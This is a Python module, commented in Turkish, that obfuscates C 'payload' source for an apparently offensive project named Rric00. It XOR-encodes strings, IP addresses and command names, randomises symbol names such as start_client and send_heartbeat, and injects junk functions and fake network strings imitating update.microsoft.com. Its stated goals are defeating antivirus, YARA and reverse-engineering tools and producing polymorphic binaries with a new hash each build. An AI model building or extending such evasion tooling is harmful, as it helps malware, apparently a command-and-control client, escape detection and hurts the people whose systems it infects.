"""
Kod Gizleme ve Karıştırma Modülü (Payload Obfuscator)
obfuscator.py

Bu modül, derleme öncesinde C kaynak kodundaki hassas dizgileri (string literals),
IP adreslerini veya komut isimlerini XOR şifrelemesi ve bayt dizileriyle maskeleyerek
statik analizi (strings, YARA, AV motorları) zorlaştırır.
"""

from datetime import datetime
import random
import secrets
import string
from typing import Dict, List, Optional, Tuple


class PayloadObfuscator:
    """
    Rric00 kaynak kodlarındaki dizgileri ve sembolleri gizleyen
    obfuscation (karıştırma) sınıfı.
    """

    DEFAULT_XOR_KEY = 0xAA

    def __init__(self, default_key: int = DEFAULT_XOR_KEY):
        """
        PayloadObfuscator başlatıcı.

        :param default_key: Varsayılan XOR anahtarı (0-255 arası tamsayı).
        """
        self.default_key = default_key & 0xFF

    def xor_encrypt_string(self, text: str, key: int = None) -> List[int]:
        """
        Verilen metni tek baytlık XOR anahtarıyla şifreler ve bayt listesi döndürür.

        :param text: Şifrelenecek düz metin (plaintext)
        :param key: Kullanılacak XOR anahtarı (None ise varsayılan kullanılır)
        :return: Şifrelenmiş baytlar listesi
        """
        k = (key if key is not None else self.default_key) & 0xFF
        raw_bytes = text.encode("utf-8")
        return [b ^ k for b in raw_bytes]

    def generate_c_xor_array(self, var_name: str, text: str, key: int = None) -> str:
        """
        C kaynak koduna doğrudan yerleştirilebilecek bir XOR şifreli karakter dizisi
        ve açma makrosu üretir.

        Örnek Çıktı:
            char cmd[] = { 0xdf, 0xda, 0xc6, 0x00 };
            crypto_xor_string(cmd, sizeof(cmd), 0xAA);

        :param var_name: C değişken adı (örn. 'cmd_download')
        :param text: Gizlenecek metin
        :param key: Kullanılacak XOR anahtarı
        :return: C kod bloğu (string)
        """
        k = (key if key is not None else self.default_key) & 0xFF
        enc_bytes = self.xor_encrypt_string(text, k)
        # Null-terminator ekle
        enc_bytes.append(0x00 ^ k)

        hex_list = ", ".join(f"0x{b:02x}" for b in enc_bytes)
        c_code = (
            f"/* '{text}' dizgisinin 0x{k:02X} ile XOR maskeli hali */\n"
            f"char {var_name}[] = {{ {hex_list} }};\n"
            f"crypto_xor_string({var_name}, sizeof({var_name}), 0x{k:02X});"
        )
        return c_code

    def generate_random_key(self) -> int:
        """
        0x01 ile 0xFE arasında rastgele kriptografik güvenli bir XOR anahtarı üretir.
        (0x00 etkisiz, 0xFF ise basit NOT işlemi olduğu için elenir)
        """
        while True:
            k = secrets.randbelow(255)
            if k not in (0, 255):
                return k


class VariableRandomizer:
    """
    C kaynak kodundaki fonksiyon ve sembol isimlerini rastgele isimlerle
    değiştirerek statik analizi ve tersine mühendisliği zorlaştıran sınıf (V2-2.5.2).
    Kaynak kodunu doğrudan değiştirmek yerine -include ile #define eşleştirmeleri enjekte eder.
    """

    # Randomize edilecek güvenli sembol listesi
    TARGET_SYMBOLS = [
        "start_client",
        "perform_key_exchange",
        "send_heartbeat",
        "crypto_ctx",
        "crypto_ctx_t",
        "net_conn_t",
    ]

    def __init__(self, prefix: str = "_r"):
        """
        :param prefix: Rastgele oluşturulacak sembollerin C geçerli öneki (varsayılan: '_r')
        """
        self.prefix = prefix
        self._mapping: Dict[str, str] = {}

    def _generate_random_name(self, length: int = 8) -> str:
        """
        Rastgele C diline uygun sembol ismi üretir (örn: '_rX9kL2pQ').
        """
        chars = string.ascii_letters + string.digits
        return self.prefix + "".join(random.choices(chars, k=length))

    def build_rename_header(self, symbols: Optional[List[str]] = None) -> str:
        """
        #define tabanlı sembol değiştirme başlık dosyasını (renames.h) üretir.
        Örnek Çıktı:
            #define start_client _rAk7xQ2m
            #define send_heartbeat _rBn3pL9w
        """
        targets = symbols or self.TARGET_SYMBOLS
        lines = [
            "/* Rric00 Otomatik Üretilmiş Sembol Randomizasyon Başlığı (renames.h) */",
            "/* Bu başlık derleme sırasında GCC/MinGW'ye '-include' ile enjekte edilir */",
            f"/* Üretim zamanı: {datetime.now().isoformat()} */",
            "#ifndef _RRIC00_RENAMES_H",
            "#define _RRIC00_RENAMES_H",
            "",
        ]

        for sym in targets:
            new_name = self._generate_random_name()
            self._mapping[sym] = new_name
            lines.append(f"#define {sym} {new_name}")

        lines.extend(["", "#endif /* _RRIC00_RENAMES_H */", ""])
        return "\n".join(lines)

    def get_compiler_flag(self, header_path: str) -> str:
        """Derleyiciye geçirilecek -include bayrağını üretir."""
        return f"-include {header_path}"

    @property
    def mapping(self) -> Dict[str, str]:
        """Orijinal -> Randomize isim eşleşmesini döndürür."""
        return dict(self._mapping)


class JunkCodeInjector:
    """
    Derleme öncesinde C koduna anlamsız ama sözdizimsel olarak geçerli
    junk kod blokları enjekte eden sınıf (V2-2.5.3).
    
    Amacı:
      1. Statik analiz ve decompilation (IDA Pro, Ghidra) CFG (Control Flow Graph) karmaşıklığını artırmak
      2. __attribute__((used)) ile -O2 derleyici optimizasyonunun kodu silmesini engellemek
      3. Her derlemede farklı hash ve binary imzası üretmek (polimorfik binary)
      4. Sahte ağ dizgileri ile heuristik analizleri yanıltmak
    """

    # Junk fonksiyon şablonları (__attribute__((used)) ile dead code elimination engellenir)
    JUNK_FUNCTION_TEMPLATES = [
        """
static void __attribute__((used)) _jf_{id}(void) {{
    volatile int _a = {val1};
    volatile int _b = {val2};
    volatile int _c = _a ^ _b;
    (void)_c;
}}
""",
        """
static int __attribute__((used)) _jc_{id}(int x) {{
    if ((x * x + {val1}) % 2 == {val2} % 2) {{
        return x + {val1};
    }}
    return x;
}}
""",
        """
static void __attribute__((used)) _js_{id}(void) {{
    volatile char _buf[] = "{fake_string}";
    volatile int _len = sizeof(_buf);
    (void)_len;
    for (volatile int _i = 0; _i < _len; _i++) {{
        _buf[_i] ^= 0x{xor_key:02x};
    }}
}}
""",
    ]

    # Sahte ağ / protokol dizgileri
    FAKE_STRINGS = [
        "GET /api/v2/health HTTP/1.1",
        "Content-Type: application/json",
        "Mozilla/5.0 (Windows NT 10.0; Win64)",
        "dns.google.com",
        "update.microsoft.com",
        "TLSv1.3 handshake complete",
        "Server: nginx/1.24.0",
        "Connection: keep-alive",
    ]

    def __init__(self, count: int = 15):
        """
        :param count: Üretilecek junk kod bloğu sayısı (varsayılan: 15)
        """
        self.count = max(1, count)

    def generate_junk_header(self) -> str:
        """
        Rastgele junk fonksiyonlar ve sahte dizgiler içeren C başlık dosyasını üretir.
        GCC/MinGW'ye '-include' ile enjekte edilir.
        """
        lines = [
            "/* Rric00 Otomatik Üretilmiş Junk Code Bloğu — Polimorfik Payload (V2-2.5.3) */",
            f"/* Üretim zamanı: {datetime.now().isoformat()} | Blok Sayısı: {self.count} */",
            "#ifndef _RRIC00_JUNK_H",
            "#define _RRIC00_JUNK_H",
            "#include <stdlib.h>",
            "",
        ]

        for i in range(self.count):
            template = random.choice(self.JUNK_FUNCTION_TEMPLATES)
            code = template.format(
                id=f"{i:04x}",
                val1=random.randint(1, 99999),
                val2=random.randint(1, 99999),
                fake_string=random.choice(self.FAKE_STRINGS),
                xor_key=random.randint(0x01, 0xFE),
            )
            lines.append(code.strip("\n"))

        lines.extend(["", "#endif /* _RRIC00_JUNK_H */", ""])
        return "\n".join(lines)

    def get_compiler_flag(self, header_path: str) -> str:
        """Derleyiciye geçirilecek -include bayrağını üretir."""
        return f"-include {header_path}"


